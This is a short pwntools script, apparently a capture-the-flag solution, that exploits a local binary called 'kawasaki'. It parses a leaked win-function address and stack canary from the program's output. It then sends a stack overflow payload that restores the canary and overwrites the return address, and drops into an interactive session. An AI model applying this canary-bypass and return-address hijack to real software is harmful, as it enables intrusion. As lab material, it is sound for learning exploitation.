from pwn import *

p = process("./binaries/kawasaki")

p.recvuntil(b'@')

ext = p.recvuntil(b'\n', drop=True);
win = int(ext, 16)

p.recvuntil(b'[')
ext = p.recvuntil(b']').replace(b']', b'')
print(ext)
canary = int(ext, 16)

payload = b'A' * (0x48 - 0x19) + p64(canary) + b'A' * 0x11 + p64(win)
p.sendline(payload);
p.interactive()